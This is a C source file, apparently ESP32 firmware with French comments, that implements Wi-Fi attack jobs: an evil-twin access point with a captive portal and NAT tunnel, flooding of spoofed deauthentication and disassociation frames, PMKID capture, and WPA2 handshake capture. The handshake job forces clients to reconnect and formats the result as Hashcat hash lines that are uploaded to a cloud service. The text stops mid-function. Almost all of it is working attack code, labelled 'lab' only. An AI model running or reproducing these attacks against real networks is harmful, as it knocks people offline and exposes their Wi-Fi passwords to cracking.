#include <stdbool.h>
#include <stdint.h>
#include <string.h>
#include "esp_log.h"
#include "esp_attr.h"
#include "esp_wifi.h"
#include "esp_event.h"
#include "esp_netif.h"
#include "esp_timer.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "freertos/event_groups.h"
#include "radio.h"
#include "jobs.h"
#include "portal.h"
#include "eapol.h"
#include "cloud.h"
#include "app_config.h"

// F15 : travaux exécutés par radio_task. Ils ne touchent ni au mode Wi-Fi (fait par l'arbitre)
// ni au scan : ils utilisent la radio qui leur est prêtée, puis rendent la main.

static const char *TAG = "jobs";

/* ------------------------------ Portail ------------------------------- */

struct portal_arg {
    char ssid[33];
    bool nat;                       // tunnel NAPT SoftAP -> 4G (lab)
};

_Static_assert(sizeof(struct portal_arg) <= RADIO_JOB_ARG_MAX, "paramètres evil trop grands pour la file");

static esp_err_t job_evil(void *arg)
{
    const struct portal_arg *a = (const struct portal_arg *)arg;
    const char *ssid = (a != NULL) ? a->ssid : AP_SSID;
    const bool nat = (a != NULL) && a->nat;
    esp_err_t e = portal_wifi_start(ssid, 0);
    if (e != ESP_OK) {
        return e;
    }
    e = portal_dns_start();
    if (e != ESP_OK) {
        portal_wifi_stop();
        return e;
    }
    e = portal_http_start();
    if (e != ESP_OK) {
        portal_dns_stop();
        portal_wifi_stop();
        return e;
    }
    bool nat_on = false;
    if (nat) {
        // Portail captif conservé : si le tunnel n'est pas disponible (NAPT non compilé, pas
        // d'adresse sur le SoftAP), le travail reste utile au lieu d'échouer.
        nat_on = portal_nat_start() == ESP_OK;
        if (!nat_on) {
            ESP_LOGW(TAG, "evil twin : tunnel NAT demandé mais non actif, portail captif seul");
        }
    }
    ESP_LOGW(TAG, "evil twin : SoftAP \"%s\" en %s%s (lab uniquement)", ssid, PORTAL_AP_IP_ADDR,
             nat_on ? " + tunnel NAPT 4G" : "");
    // Avec le tunnel, l'activité des clients ne passe pas par le portail HTTP : seule la durée
    // demandée arrête le travail (l'échéance de l'arbitre le borne de toute façon).
    while (!radio_should_stop()) {
        if (!nat_on && portal_idle_s() >= (uint32_t)MAINT_TIMEOUT_S) {
            ESP_LOGI(TAG, "portail inactif depuis %d s : fermeture", MAINT_TIMEOUT_S);
            break;
        }
        vTaskDelay(pdMS_TO_TICKS(500));
        radio_wdt_reset();
    }
    portal_nat_stop();
    portal_http_stop();
    portal_dns_stop();
    portal_wifi_stop();
    return ESP_OK;
}

/* ------------------------------- Pause -------------------------------- */

static esp_err_t job_idle(void *arg)
{
    (void)arg;
    while (!radio_should_stop()) {
        vTaskDelay(pdMS_TO_TICKS(500));
        radio_wdt_reset();
    }
    return ESP_OK;
}

/* ------------------------------- Deauth -------------------------------- */

struct deauth_arg {
    uint8_t bssid[6];
    uint8_t client[6];
    bool have_client;
    uint8_t channel;
    uint32_t dur_s;
};

_Static_assert(sizeof(struct deauth_arg) <= RADIO_JOB_ARG_MAX, "paramètres deauth trop grands pour la file");

static bool parse_mac(const char *s, uint8_t out[6])
{
    if (s == NULL || strlen(s) < 17) {
        return false;
    }
    for (int i = 0; i < 6; i++) {
        unsigned v = 0;
        for (int k = 0; k < 2; k++) {
            char c = s[i * 3 + k];
            unsigned d;
            if (c >= '0' && c <= '9') {
                d = (unsigned)(c - '0');
            } else if (c >= 'a' && c <= 'f') {
                d = (unsigned)(c - 'a' + 10);
            } else if (c >= 'A' && c <= 'F') {
                d = (unsigned)(c - 'A' + 10);
            } else {
                return false;
            }
            v = (v << 4) | d;
        }
        if (i < 5 && s[i * 3 + 2] != ':') {
            return false;
        }
        out[i] = (uint8_t)v;
    }
    return true;
}

static int build_mgmt(uint8_t f[26], uint8_t subtype, const uint8_t bssid[6],
                      const uint8_t da[6], uint16_t seq, uint8_t reason)
{
    memset(f, 0, 26);
    f[0] = subtype;                                // 0xC0 deauth, 0xA0 disassoc
    f[1] = 0x00;
    memcpy(f + 4, da, 6);                          // destinataire
    memcpy(f + 10, bssid, 6);                      // émetteur = BSSID usurpé
    memcpy(f + 16, bssid, 6);                      // BSSID
    f[22] = (uint8_t)((seq & 0x0F) << 4);
    f[23] = (uint8_t)(seq >> 4);
    f[24] = reason;
    return 26;
}

static esp_err_t job_deauth(void *arg)
{
    const struct deauth_arg *a = (const struct deauth_arg *)arg;
    esp_err_t e = esp_wifi_set_channel(a->channel, WIFI_SECOND_CHAN_NONE);
    if (e != ESP_OK) {
        ESP_LOGE(TAG, "deauth : canal %u refusé (%s)", (unsigned)a->channel, esp_err_to_name(e));
        return e;
    }
    static const uint8_t bcast[6] = { 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF };
    uint8_t frame[26];
    uint16_t seq = 0;
    uint32_t sent = 0, tx_total = 0, tx_err = 0;
    esp_err_t first_err = ESP_OK;
    int64_t end = esp_timer_get_time() + (int64_t)a->dur_s * 1000000;
    ESP_LOGW(TAG, "deauth (lab) : %02x:%02x:%02x:%02x:%02x:%02x canal %u, %u s",
             (unsigned)a->bssid[0], (unsigned)a->bssid[1], (unsigned)a->bssid[2],
             (unsigned)a->bssid[3], (unsigned)a->bssid[4], (unsigned)a->bssid[5],
             (unsigned)a->channel, (unsigned)a->dur_s);
    while (!radio_should_stop() && esp_timer_get_time() < end) {
        for (int i = 0; i < DEAUTH_BURST; i++) {
            esp_err_t tx;
            tx_total++;
            build_mgmt(frame, 0xC0, a->bssid, bcast, seq++, 7);          // deauth broadcast
            tx = esp_wifi_80211_tx(WIFI_IF_STA, frame, (int)sizeof frame, false);
            if (tx != ESP_OK) { tx_err++; if (first_err == ESP_OK) first_err = tx; }
            tx_total++;
            build_mgmt(frame, 0xA0, a->bssid, bcast, seq++, 8);          // disassoc broadcast
            tx = esp_wifi_80211_tx(WIFI_IF_STA, frame, (int)sizeof frame, false);
            if (tx != ESP_OK) { tx_err++; if (first_err == ESP_OK) first_err = tx; }
            if (a->have_client) {
                tx_total++;
                build_mgmt(frame, 0xC0, a->bssid, a->client, seq++, 7);
                tx = esp_wifi_80211_tx(WIFI_IF_STA, frame, (int)sizeof frame, false);
                if (tx != ESP_OK) { tx_err++; if (first_err == ESP_OK) first_err = tx; }
                tx_total++;
                build_mgmt(frame, 0xA0, a->bssid, a->client, seq++, 8);
                tx = esp_wifi_80211_tx(WIFI_IF_STA, frame, (int)sizeof frame, false);
                if (tx != ESP_OK) { tx_err++; if (first_err == ESP_OK) first_err = tx; }
            }
            if (i + 1 < DEAUTH_BURST) {                                  // pas d'attente après la rafale
                vTaskDelay(pdMS_TO_TICKS(DEAUTH_BURST_MS));
            }
        }
        sent += DEAUTH_BURST;
        // DEAUTH_PERIOD_MS est l'écart entre deux rafales (fin de l'une, début de la suivante),
        // pas une période début-à-début : une rafale dure (DEAUTH_BURST - 1) * DEAUTH_BURST_MS,
        // soit 300 ms ici. Retrancher DEAUTH_BURST * DEAUTH_BURST_MS (320 ms) de DEAUTH_PERIOD_MS
        // (100 ms) donnait donc toujours le plancher de 1 ms : c'est la pause elle-même qu'on applique.
        vTaskDelay(pdMS_TO_TICKS(DEAUTH_PERIOD_MS));
        radio_wdt_reset();
    }
    // sent ne compte que les rafales complètes : une rafale interrompue n'est ni un succès ni un échec.
    uint32_t tx_ok = tx_total - tx_err;
    // Aucune rafale (arrêt immédiat) n'est pas un échec ; en revanche, si toutes les émissions d'une
    // rafale ont échoué, l'erreur doit remonter au lieu d'un ESP_OK trompeur.
    esp_err_t ret = (sent > 0 && tx_ok == 0 && first_err != ESP_OK) ? first_err : ESP_OK;
    if (ret != ESP_OK) {
        ESP_LOGE(TAG, "deauth : aucune trame transmise sur %u tentative(s) (%s)", tx_total,
                 esp_err_to_name(ret));
    } else {
        ESP_LOGW(TAG, "deauth : terminé, %u cycles, %u/%u tx ok, %u erreur(s)%s%s", sent, tx_ok, tx_total,
                 tx_err, first_err != ESP_OK ? ", premier code " : "",
                 first_err != ESP_OK ? esp_err_to_name(first_err) : "");
    }
    return ret;
}

/* -------------------------------- PMKID -------------------------------- */

struct pmkid_arg {
    uint8_t bssid[6];
    uint8_t channel;
    uint32_t timeout_s;
    char ssid[33];
};

_Static_assert(sizeof(struct pmkid_arg) <= RADIO_JOB_ARG_MAX, "paramètres pmkid trop grands pour la file");

static esp_err_t job_pmkid(void *arg)
{
    const struct pmkid_arg *a = (const struct pmkid_arg *)arg;
    char line[PMKID_HC22000_LEN];
    esp_err_t e = eapol_pmkid_capture(a->bssid, a->ssid, a->channel, a->timeout_s, line, sizeof line);
    const bool found = (e == ESP_OK);
    esp_err_t pub = cloud_publish_pmkid(a->bssid, a->ssid, found ? line : "", found);
    if (pub != ESP_OK) {
        ESP_LOGW(TAG, "PMKID : publication de l'ack impossible (%s)", esp_err_to_name(pub));
    }
    if (found) {
        ESP_LOGI(TAG, "PMKID : %s", line);   // ligne recopiable à la main depuis le moniteur
    }
    return e;
}

/* ----------------------------- Handshake ------------------------------ */

// Capture d'un handshake WPA2 complet (M1+M2), technique classique d'aircrack-ng : on force un
// client déjà associé à se reconnecter (rafale de deauth 0xC0 usurpant l'AP, même trame que le
// travail deauth) puis on écoute en mode promiscuous le 4-way handshake qui en résulte. Seuls M1
// (ANonce + Replay Counter, depuis l'AP) et M2 (MIC + trame EAPOL complète, depuis le client) sont
// gardés : la paire est validée par l'égalité des Replay Counters, puis publiée sur ack au format
// Hashcat 22000 (type 02, WPA*02*). M3/M4 ne servent pas au craquage hors ligne.

struct handshake_arg {
    uint8_t bssid[6];
    uint8_t channel;
    uint8_t ssid_len;
    uint32_t timeout_s;
    char ssid[33];
};

_Static_assert(sizeof(struct handshake_arg) <= RADIO_JOB_ARG_MAX, "paramètres handshake trop grands pour la file");

// Offsets depuis le début de la trame EAPOL (IEEE 802.11-2020 §12.7.2) : version+type+longueur (4 o)
// puis Descriptor Type(1) + Key Info(2) + Key Length(2) + Replay Counter(8) + Key Nonce(32) + …
#define HS_EAPOL_LLC_LEN   8       // en-tête LLC/SNAP (AA AA 03 + OUI + ethertype 0x888E)
#define HS_KEY_DESC_TYPE   0       // 1 octet dans le corps EAPOL-Key (0x02 = RSN/WPA2)
#define HS_KEY_INFO        1       // 2 octets, poids fort d'abord
#define HS_KEY_REPLAY      5       // 8 octets (Replay Counter)
#define HS_KEY_NONCE       13      // 32 octets (ANonce dans M1)
#define HS_KEY_MIC         77      // 16 octets
#define HS_KEY_MIN         95      // corps minimal lu (jusqu'à Key Data Length inclus)
#define HS_REPLAY_LEN      8
#define HS_NONCE_LEN       32
#define HS_MIC_LEN         16
#define HS_KEYINFO_PAIRWISE 0x0008
#define HS_KEYINFO_INSTALL  0x0040
#define HS_KEYINFO_ACK      0x0080
#define HS_KEYINFO_MIC      0x0100

#define HS_FC_TYPE_MASK    0x000C
#define HS_FC_SUBTYPE_MASK 0x00F0
#define HS_FC_TODS_MASK    0x0100
#define HS_FC_FROMDS_MASK  0x0200
#define HS_FC_TYPE_DATA    0x0008
#define HS_FC_ORDER_MASK   0x8000
#define HS_FC_DEAUTH       0x00C0
#define HS_REASON_CLASS3   7       // même raison que le travail deauth (défaut d'aireplay-ng)

#define HS_HASH_CAP ((size_t)sizeof s_hs_hash)

typedef struct __attribute__((packed)) {
    uint16_t frame_ctrl;
    uint16_t duration;
    uint8_t addr1[6];
    uint8_t addr2[6];
    uint8_t addr3[6];
    uint16_t seq_ctrl;
} hs_hdr_t;

typedef struct {
    const uint8_t *eapol;      // début de la trame EAPOL (version, type, longueur, corps)
    uint16_t len;
    const uint8_t *sta;        // client, déduit du header 802.11 (jamais l'AP)
} hs_eapol_t;

// Écrit par le callback promiscuous (tâche Wi-Fi), lu par le travail après l'arrêt de l'écoute.
static volatile bool s_hs_listen;
static volatile bool s_hs_m1;
static volatile bool s_hs_done;
static uint8_t s_hs_bssid[6];
static uint8_t s_hs_anonce[HS_NONCE_LEN];
static uint8_t s_hs_replay[HS_REPLAY_LEN];
static uint8_t s_hs_sta[6];
static uint8_t s_hs_mic[HS_MIC_LEN];
static uint8_t s_hs_eapol[HANDSHAKE_EAPOL_MAX];
static uint16_t s_hs_eapol_len;
static char s_hs_hash[HANDSHAKE_HASH_MAX];
static uint16_t s_hs_seq;

// Isole la trame EAPOL (ethertype 0x888E) d'une trame data 802.11 échangée avec le BSSID ciblé.
static bool IRAM_ATTR hs_extract(const wifi_promiscuous_pkt_t *pkt, const uint8_t bssid[6], hs_eapol_t *out)
{
    uint16_t sig_len = pkt->rx_ctrl.sig_len;
    if (sig_len < sizeof(hs_hdr_t)) {
        return false;
    }
    const hs_hdr_t *hdr = (const hs_hdr_t *)pkt->payload;
    uint16_t fc = hdr->frame_ctrl;
    if ((fc & HS_FC_TYPE_MASK) != HS_FC_TYPE_DATA) {
        return false;
    }

    bool to_ds = (fc & HS_FC_TODS_MASK) != 0;
    bool from_ds = (fc & HS_FC_FROMDS_MASK) != 0;
    const uint8_t *ap;
    const uint8_t *sta;
    if (to_ds && !from_ds) {              // STA -> AP (M2, M4)
        ap = hdr->addr1;
        sta = hdr->addr2;
    } else if (!to_ds && from_ds) {        // AP -> STA (M1, M3)
        ap = hdr->addr2;
        sta = hdr->addr1;
    } else {
        return false;                     // IBSS/mesh : hors sujet ici
    }
    if (memcmp(ap, bssid, 6) != 0) {
        return false;
    }

    uint16_t hdr_len = (uint16_t)sizeof(hs_hdr_t);
    uint8_t subtype = (uint8_t)((fc & HS_FC_SUBTYPE_MASK) >> 4);
    if (subtype >= 8 && subtype <= 11) {  // QoS Data : en-tête allongé
        hdr_len += 2;
        if ((fc & HS_FC_ORDER_MASK) != 0) {
            hdr_len += 4;
        }
    }
    if (sig_len <= (uint16_t)(hdr_len + HS_EAPOL_LLC_LEN + 4)) {
        return false;
    }

    const uint8_t *p = pkt->payload + hdr_len;
    uint16_t len = (uint16_t)(sig_len - hdr_len);
    if (p[0] != 0xAA || p[1] != 0xAA || p[2] != 0x03) {
        return false;
    }
    if (p[6] != 0x88 || p[7] != 0x8E) {   // ethertype EAPOL
        return false;
    }
    out->eapol = p + HS_EAPOL_LLC_LEN;
    out->len = (uint16_t)(len - HS_EAPOL_LLC_LEN);
    out->sta = sta;
    return out->len >= 4 && out->eapol[1] == 0x03;     // type EAPOL-Key
}

// Callback promiscuous : mémorise ANonce + Replay Counter du M1, puis valide et garde le M2
// (même Replay Counter) d'un vrai client. Aucun log ici (contexte de la tâche Wi-Fi).
static void IRAM_ATTR hs_rx_cb(void *buf, wifi_promiscuous_pkt_type_t type)
{
    if (!s_hs_listen || s_hs_done) {
        return;
    }
    if (type != WIFI_PKT_DATA) {
        return;
    }

    hs_eapol_t ef;
    if (!hs_extract((const wifi_promiscuous_pkt_t *)buf, s_hs_bssid, &ef)) {
        return;
    }

    const uint8_t *key = ef.eapol + 4;
    uint16_t key_len = (uint16_t)(ef.len - 4);
    if (key_len < HS_KEY_MIN) {
        return;
    }
    if (key[HS_KEY_DESC_TYPE] != 0x02) {
        return;                           // descripteur RSN/WPA2 uniquement
    }

    uint16_t info = (uint16_t)(((uint16_t)key[HS_KEY_INFO] << 8) | key[HS_KEY_INFO + 1]);
    if ((info & HS_KEYINFO_PAIRWISE) == 0) {
        return;
    }
    bool ack = (info & HS_KEYINFO_ACK) != 0;
    bool mic = (info & HS_KEYINFO_MIC) != 0;
    bool install = (info & HS_KEYINFO_INSTALL) != 0;
    bool is_msg1 = ack && !mic && !install;
    bool is_msg2 = !ack && mic && !install;

    if (is_msg1) {
        memcpy(s_hs_replay, key + HS_KEY_REPLAY, HS_REPLAY_LEN);
        memcpy(s_hs_anonce, key + HS_KEY_NONCE, HS_NONCE_LEN);
        s_hs_m1 = true;
        return;
    }

    if (!is_msg2 || !s_hs_m1 || ef.len > HANDSHAKE_EAPOL_MAX) {
        return;
    }
    if (memcmp(key + HS_KEY_REPLAY, s_hs_replay, HS_REPLAY_LEN) != 0) {
        return;                           // paire M1/M2 incohérente
    }
    memcpy(s_hs_sta, ef.sta, 6);
    memcpy(s_hs_mic, key + HS_KEY_MIC, HS_MIC_LEN);
    memcpy(s_hs_eapol, ef.eapol, ef.len);
    memset(s_hs_eapol + 4 + HS_KEY_MIC, 0, HS_MIC_LEN);   // hashcat recalcule le MIC sur ce champ nul
    s_hs_eapol_len = ef.len;
    s_hs_done = true;
}

static void hs_deauth_burst(const uint8_t bssid[6])
{
    static const uint8_t bcast[6] = { 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF };
    uint8_t frame[26];
    for (int i = 0; i < HANDSHAKE_DEAUTH_BURST; i++) {
        build_mgmt(frame, HS_FC_DEAUTH, bssid, bcast, s_hs_seq++, HS_REASON_CLASS3);
        esp_err_t e = esp_wifi_80211_tx(WIFI_IF_STA, frame, (int)sizeof frame, false);
        if (e != ESP_OK) {
            ESP_LOGW(TAG, "handshake : deauth non transmis (%s)", esp_err_to_name(e));
        }
        if (i + 1 < HANDSHAKE_DEAUTH_BURST) {
            vTaskDelay(pdMS_TO_TICKS(HANDSHAKE_DEAUTH_MS));
        }
    }
}

static void hs_mac_str(char *out, const uint8_t mac[6])
{
    static const char HEX[] = "0123456789abcdef";
    for (int i = 0; i < 6; i++) {
        out[i * 3] = HEX[mac[i] >> 4];
        out[i * 3 + 1] = HEX[mac[i] & 0x0F];
        out[i * 3 + 2] = (i < 5) ? ':' : '\0';
    }
}

static void hs_hash_ch(size_t *pos, char c)
{
    if (*pos + 1 < HS_HASH_CAP) {
        s_hs_hash[*pos] = c;
        (*pos)++;
    }
    s_hs_hash[*pos < HS_HASH_CAP ? *pos : HS_HASH_CAP - 1] = '\0';
}

static void hs_hash_hex(size_t *pos, const uint8_t *data, size_t len)
{
    static const char HEX[] = "0123456789abcdef";
    for (size_t i = 0; i < len && *pos + 2 < HS_HASH_CAP; i++) {
        s_hs_hash[*pos] = HEX[data[i] >> 4];
        (*pos)++;
        s_hs_hash[*pos] = HEX[data[i] & 0x0F];
        (*pos)++;
    }
    s_hs_hash[*pos < HS_HASH_CAP ? *pos : HS_HASH_CAP - 1] = '\0';
}

// Ligne Hashcat 22000 type 02 : WPA*02*MIC*BSSID*STA*ESSID*ANONCE*EAPOL*MESSAGEPAIR.
static void hs_hash_build(const struct handshake_arg *a)
{
    static const char PREFIX[] = "WPA*02*";
    size_t pos = 0;
    for (size_t i = 0; PREFIX[i] != '\0'; i++) {
        hs_hash_ch(&pos, PREFIX[i]);
    }
    hs_hash_hex(&pos, s_hs_mic, HS_MIC_LEN);
    hs_hash_ch(&pos, '*');
    hs_hash_hex(&pos, a->bssid, 6);
    hs_hash_ch(&pos, '*');
    hs_hash_hex(&pos, s_hs_sta, 6);
    hs_hash_ch(&pos, '*');
    hs_hash_hex(&pos, (const uint8_t *)a->ssid, a->ssid_len);
    hs_hash_ch(&pos, '*');
    hs_hash_hex(&pos, s_hs_anonce, HS_NONCE_LEN);
    hs_hash_ch(&pos, '*');
    hs_hash_hex(&pos, s_hs_eapol, s_hs_eapol_len);
    hs_hash_ch(&pos, '*');
    hs_hash_ch(&pos, '0');                 // message pair 00 : paire M1+M2 fraîche
    hs_hash_ch(&pos, '0');
}

static esp_err_t job_handshake(void *arg)
{
    const struct handshake_arg *a = (const struct handshake_arg *)arg;
    esp_err_t e = esp_wifi_set_channel(a->channel, WIFI_SECOND_CHAN_NONE);
    if (e != ESP_OK) {
        ESP_LOGE(TAG, "handshake : canal %u refusé (%s)", (unsigned)a->channel, esp_err_to_name(e));
        return e;
    }

    memcpy(s_hs_bssid, a->bssid, sizeof s_hs_bssid);
    s_hs_m1 = false;
    s_hs_done = false;
    s_hs_eapol_len = 0;

    wifi_promiscuous_filter_t filt = { .filter_mask = WIFI_PROMIS_FILTER_MASK_DATA };
    e = esp_wifi_set_promiscuous_filter(&filt);
    if (e == ESP_OK) {
        e = esp_wifi_set_promiscuous_rx_cb(hs_rx_cb);
    }
    if (e == ESP_OK) {
        e = esp_wifi_set_promiscuous(true);
    }
    if (e != ESP_OK) {
        ESP_LOGE(TAG, "handshake : écoute promiscuous impossible (%s)", esp_err_to_name(e));
        esp_wifi_set_promiscuous_rx_cb(NULL);
        esp_wifi_set_promiscuous(false);
        return e;
    }
    s_hs_listen = true;

    ESP_LOGW(TAG, "handshake (lab) : %02x:%02x:%02x:%02x:%02x:%02x « %.*s » canal %u, %u s",
             (unsigned)a->bssid[0], (unsigned)a->bssid[1], (unsigned)a->bssid[2],
             (unsigned)a->bssid[3], (unsigned)a->bssid[4], (unsigned)a->bssid[5],
             (int)a->ssid_len, a->ssid, (unsigned)a->channel, (unsigned)a->timeout_s);
    hs_deauth_burst(a->bssid);

    int64_t start = esp_timer_get_time();
    int64_t last_burst = start;
    while (!s_hs_done && !radio_should_stop() &&
           (esp_timer_get_time() - start) < (int64_t)a->timeout_s * 1000000) {
        vTaskDelay(pdMS_TO_TICKS(HANDSHAKE_POLL_MS));
        // Tant qu'aucun M1 n'a été vu, on relance une rafale : trames de gestion non ACKées, un
        // client en veille radio peut manquer la première. Après M1, un nouveau deauth ferait
        // repartir le handshake de zéro au lieu de laisser arriver M2.
        if (!s_hs_m1 && (esp_timer_get_time() - last_burst) >= (int64_t)HANDSHAKE_REBURST_MS * 1000) {
            ESP_LOGI(TAG, "handshake : aucun M1 vu, nouvelle rafale deauth");
            hs_deauth_burst(a->bssid);
            last_burst = esp_timer_get_time();
        }
        radio_wdt_reset();
    }

    s_hs_listen = false;
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);

    if (!s_hs_done) {
        ESP_LOGW(TAG, "handshake : timeout sans paire M1+M2 sur %02x:%02x:%02x:%02x:%02x:%02x",
                 (unsigned)a->bssid[0], (unsigned)a->bssid[1], (unsigned)a->bssid[2],
                 (unsigned)a->bssid[3], (unsigned)a->bssid[4], (unsigned)a->bssid[5]);
        return ESP_ERR_TIMEOUT;
    }

    hs_hash_build(a);
    char bssid_str[18];
    char sta_str[18];
    hs_mac_str(bssid_str, a->bssid);
    hs_mac_str(sta_str, s_hs_sta);
    ESP_LOGW(TAG, "handshake : paire M1+M2 capturée (client %s, %u o EAPOL)", sta_str,
             (unsigned)s_hs_eapol_len);
    e = cloud_publish_handshake(bssid_str, a->ssid, sta_str, s_hs_hash);
    if (e != ESP_OK) {
        ESP_LOGW(TAG, "handshake : publication du hash impossible (%s)", esp_err_to_name(e));
    }
    return e;
}

/* -------------------------------- STA --------------------------------- */

#define BIT_GOT_IP  (1u << 0)
#define BIT_FAIL    (1u << 1)

struct sta_arg {
    char ssid[33];
    char pass[64];
    uint32_t timeout_s;
};

_Static_assert(sizeof(struct sta_arg) <= RADIO_JOB_ARG_MAX, "paramètres STA trop grands pour la file");
static EventGroupHandle_t s_sta_eg;

static void on_wifi_event(void *arg, esp_event_base_t base, int32_t id, void *data)
{
    (void)arg; (void)base; (void)data;
    if (id == WIFI_EVENT_STA_DISCONNECTED && s_sta_eg != NULL) {
        xEventGroupSetBits(s_sta_eg, BIT_FAIL);
    }
}

static void on_ip_event(void *arg, esp_event_base_t base, int32_t id, void *data)
{
    (void)arg; (void)base; (void)data;
    if (id == IP_EVENT_STA_GOT_IP && s_sta_eg != NULL) {
        xEventGroupSetBits(s_sta_eg, BIT_GOT_IP);
    }
}

static esp_err_t job_sta(void *arg)
{
    const struct sta_arg *a = arg;
    esp_err_t err = ESP_ERR_NO_MEM;

    s_sta_eg = xEventGroupCreate();
    if (s_sta_eg == NULL) {
        return ESP_ERR_NO_MEM;
    }
    err = esp_event_handler_register(WIFI_EVENT, WIFI_EVENT_STA_DISCONNECTED, on_wifi_event, NULL);
    if (err != ESP_OK) {
        vEventGroupDelete(s_sta_eg);
        s_sta_eg = NULL;
        return err;
    }
    err = esp_event_handler_register(IP_EVENT, IP_EVENT_STA_GOT_IP, on_ip_event, NULL);
    if (err != ESP_OK) {
        esp_event_handler_unregister(WIFI_EVENT, WIFI_EVENT_STA_DISCONNECTED, on_wifi_event);
        vEventGroupDelete(s_sta_eg);
        s_sta_eg = NULL;
        return err;
    }

    wifi_config_t w = { 0 };
    strlcpy((char *)w.sta.ssid, a->ssid, sizeof w.sta.ssid);
    strlcpy((char *)w.sta.password, a->pass, sizeof w.sta.password);
    w.sta.threshold.authmode = WIFI_AUTH_OPEN;

    err = esp_wifi_set_config(WIFI_IF_STA, &w);
    if (err != ESP_OK) {
        goto done;
    }
    ESP_LOGW(TAG, "STA \"%s\" : tentative (le scan est en pause)", a->ssid);
    err = esp_wifi_connect();
    if (err != ESP_OK) {
        goto done;
    }

    int64_t deadline = esp_timer_get_time() + (int64_t)a->timeout_s * 1000000;
    err = ESP_ERR_TIMEOUT;
    while (esp_timer_get_time() < deadline) {
        EventBits_t b = xEventGroupWaitBits(s_sta_eg, BIT_GOT_IP | BIT_FAIL, pdTRUE, pdFALSE,
                                            pdMS_TO_TICKS(1000));
        if (b & BIT_GOT_IP) {
            err = ESP_OK;
            break;
        }
        if (b & BIT_FAIL) {
            err = ESP_FAIL;
            break;
        }
        if (radio_should_stop()) {
            break;
        }
        radio_wdt_reset();
    }
    ESP_LOGI(TAG, "STA \"%s\" : %s", a->ssid, esp_err_to_name(err));

done:
    // Désabonner AVANT de déconnecter : sinon l'évènement DISCONNECTED peut arriver sur un groupe détruit.
    esp_event_handler_unregister(IP_EVENT, IP_EVENT_STA_GOT_IP, on_ip_event);
    esp_event_handler_unregister(WIFI_EVENT, WIFI_EVENT_STA_DISCONNECTED, on_wifi_event);
    esp_wifi_disconnect();
    wifi_config_t clear = { 0 };                       // évite une reconnexion automatique après le travail
    esp_wifi_set_config(WIFI_IF_STA, &clear);
    vEventGroupDelete(s_sta_eg);
    s_sta_eg = NULL;
    esp_netif_t *ppp = esp_netif_get_handle_from_ifkey("PPP_DEF");   // clé de ESP_NETIF_DEFAULT_PPP()
    if (ppp != NULL) {
        esp_netif_set_default_netif(ppp);              // la 4G redevient la route par défaut (F15-T5)
    }
    return err;
}

/* ------------------------------ Soumissions --------------------------- */

esp_err_t job_submit_deauth(const char *bssid, const char *client, uint32_t channel, uint32_t dur_s)
{
    uint8_t mac[6];
    uint8_t cli[6];
    if (!parse_mac(bssid, mac)) {
        return ESP_ERR_INVALID_ARG;
    }
    bool have_client = (client != NULL && client[0] != '\0');
    if (have_client && !parse_mac(client, cli)) {
        return ESP_ERR_INVALID_ARG;
    }
    if (channel < WIFI_CHANNEL_MIN || channel > WIFI_CHANNEL_MAX) {
        return ESP_ERR_INVALID_ARG;
    }
    if (dur_s == 0) {
        dur_s = DEAUTH_DEFAULT_S;
    }
    if (dur_s > DEAUTH_MAX_S) {
        dur_s = DEAUTH_MAX_S;
    }
    struct deauth_arg arg = { 0 };
    memcpy(arg.bssid, mac, 6);
    arg.have_client = have_client;
    if (have_client) {
        memcpy(arg.client, cli, 6);
    }
    arg.channel = (uint8_t)channel;
    arg.dur_s = dur_s;
    const radio_job_t job = {
        .name = "deauth",
        .needs = WIFI_MODE_STA,
        .run = job_deauth,
        .arg = &arg,
        .arg_size = sizeof arg,
        .max_s = dur_s + 2,
    };
    return radio_submit(&job);
}

esp_err_t job_submit_pmkid(const char *bssid, const char *ssid, uint32_t channel, uint32_t timeout_s)
{
    uint8_t mac[6];
    if (!parse_mac(bssid, mac)) {
        return ESP_ERR_INVALID_ARG;
    }
    if (ssid == NULL || ssid[0] == '\0' || strlen(ssid) > 32) {
        return ESP_ERR_INVALID_ARG;
    }
    if (channel < WIFI_CHANNEL_MIN || channel > WIFI_CHANNEL_MAX) {
        return ESP_ERR_INVALID_ARG;
    }
    if (timeout_s == 0) {
        timeout_s = PMKID_TIMEOUT_S;
    }
    if (timeout_s > PMKID_TIMEOUT_MAX_S) {
        timeout_s = PMKID_TIMEOUT_MAX_S;
    }
    struct pmkid_arg arg = { 0 };
    memcpy(arg.bssid, mac, 6);
    strlcpy(arg.ssid, ssid, sizeof arg.ssid);
    arg.channel = (uint8_t)channel;
    arg.timeout_s = timeout_s;
    const radio_job_t job = {
        .name = "pmkid",
        .needs = WIFI_MODE_STA,
        .run = job_pmkid,
        .arg = &arg,
        .arg_size = sizeof arg,
        .max_s = timeout_s + 5,          // marge pour l'association et le nettoyage
    };
    return radio_submit(&job);
}

esp_err_t job_submit_handshake(const char *bssid, const char *ssid, uint32_t channel, uint32_t timeout_s)
{
    uint8_t mac[6];
    if (!parse_mac(bssid, mac)) {
        return ESP_ERR_INVALID_ARG;
    }
    if (ssid == NULL || ssid[0] == '\0' || strlen(ssid) > 32) {
        return ESP_ERR_INVALID_ARG;
    }
    if (channel < WIFI_CHANNEL_MIN || channel > WIFI_CHANNEL_MAX) {
        return ESP_ERR_INVALID_ARG;
    }
    if (timeout_s == 0) {
        timeout_s = HANDSHAKE_TIMEOUT_S;
    }
    if (timeout_s > HANDSHAKE_MAX_S) {
        timeout_s = HANDSHAKE_MAX_S;
    }
    struct handshake_arg arg = { 0 };
    memcpy(arg.bssid, mac, 6);
    strlcpy(arg.ssid, ssid, sizeof arg.ssid);
    arg.ssid_len = (uint8_t)strlen(arg.ssid);
    arg.channel = (uint8_t)channel;
    arg.timeout_s = timeout_s;
    const radio_job_t job = {
        .name = "handshake",
        .needs = WIFI_MODE_STA,
        .run = job_handshake,
        .arg = &arg,
        .arg_size = sizeof arg,
        .max_s = timeout_s + HANDSHAKE_MARGIN_S,
    };
    return radio_submit(&job);
}

esp_err_t job_submit_evil(const char *ssid, uint32_t dur_s, bool nat)
{
    if (ssid == NULL || ssid[0] == '\0' || strlen(ssid) > 32) {
        return ESP_ERR_INVALID_ARG;
    }
    struct portal_arg arg = { 0 };
    strlcpy(arg.ssid, ssid, sizeof arg.ssid);
    arg.nat = nat;
    const radio_job_t job = {
        .name = "evil",
        .needs = WIFI_MODE_APSTA,
        .run = job_evil,
        .arg = &arg,
